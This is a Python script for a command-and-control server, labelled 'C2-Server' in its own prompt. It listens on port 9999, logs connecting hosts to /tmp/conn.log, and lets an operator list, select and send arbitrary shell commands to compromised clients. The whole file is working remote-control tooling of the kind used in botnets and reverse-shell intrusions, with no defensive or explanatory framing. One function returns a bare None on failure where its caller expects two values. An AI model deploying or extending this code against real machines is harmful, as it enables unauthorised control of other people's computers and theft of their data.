import socket
import sys

import threading
import time
from queue import Queue

NO_OF_THREADS = 2
JOB_NUMBER = [1,2]
queue = Queue()
all_connections = []
all_addresses   = []
accepted_conn_file = "/tmp/conn.log" 
open(f"{accepted_conn_file}","a").close()

# Creating the Socket
def createSocket():
    try:
        global host
        global port
        global sock

        host = ""
        port = 9999 
        sock = socket.socket()
        print("Created Socket - " + str(sock))
    except socket.error as msg:
        print("Socket Creation error -" + str(msg) )

# Binding the Socket and listening for connections
def binding_socket_with_port():
    try:
        global host
        global port
        global sock

        sock.bind((host,port))      # bind() expects a tuple as argument
        sock.listen(5)              # listen for 5 connections only  
        print("Listening for CONNECTIONS...")
        with open(f"{accepted_conn_file}",'a') as f:
            f.write("Listening for CONNECTIONS...\n")

    except socket.error as msg:
        print("Socket Binding Error - " + str(msg))
        print("Retrying.....")
        binding_socket_with_port()

# Accepting Connections and Storing them
def accept_connections():
    for c in all_connections:           # Closing previous connections
        c.close()

    del all_connections[:]      
    del all_addresses[:]

    while True:
        try:
            print("Socket is ready to Accept Connections...")
            conn , ipaddress = sock.accept()        # Accepting connections
            sock.setblocking(1)                     # setting the Blocking Mode

            all_connections.append(conn)            # St    oring every connections object and source IP
            all_addresses.append(ipaddress)         

            with open(f"{accepted_conn_file}",'a') as f:
                f.write(f"{all_addresses}\n")

            print(f"Connection Address - {ipaddress[0]}")     
        except:
            print("Error Accepting Connections")

# interactive custom shell
def start_custom_shell():
    while True:
        cmd = input("C2-Server>> ")
        if cmd == "list":
            list_connections()
        elif "select" in cmd:
            conn , ip = get_connections(cmd)
            if conn is not None:
                send_commands(conn,ip)
        else:
            print(f"Command not Found")

def list_connections():
    results = ""
    print("-------CONNECTED-CLIENTS--------")
    for i , conn in enumerate(all_connections):
        try:
            conn.send(str.encode("  "))
            conn.recv(512)
        except:
            del all_connections[i]
            del all_addresses[i]
            continue
        results = str(i) + "  -  " + str(all_addresses[i][0]) + ":" + str(all_addresses[i][1])
        print(results)

def get_connections(cmd):
    try:
        target = cmd.replace('select','')
        target = int(target)
        conn = all_connections[target]
        print("You are connected to : "+ all_addresses[target][0]) # displaying ip alone
        #print(str(all_addresses[target][0])+"> ",end="")
        return conn , str(all_addresses[target][0])
    except:
        print("Selection Not Valid")
        return None

def send_commands(conn,ip):
    while True:
        try:
            # cmd = input(f"{ip}> ")
            cmd = input()
            if cmd == "quit":
                conn.close( )
                break
            if len(str.encode(cmd)) > 0:
                conn.send(str.encode(cmd))
                client_res = str(conn.recv(20480),"utf-8")
                print(client_res + ip + "> ",end="")
        except:
            print("Error Sending Commands")
            break


def create_workers():
    for i in range(NO_OF_THREADS):
        t = threading.Thread(target=work)
        t.daemon = True
        t.start()

def work():
    while True:
        x = queue.get()
        if x == 1:
            createSocket()
            binding_socket_with_port()
            accept_connections()
        elif x == 2:
            time.sleep(0.5)
            start_custom_shell()
        queue.task_done()

def create_jobs():
    for i in JOB_NUMBER:
        queue.put(i)
    queue.join()

create_workers()
create_jobs()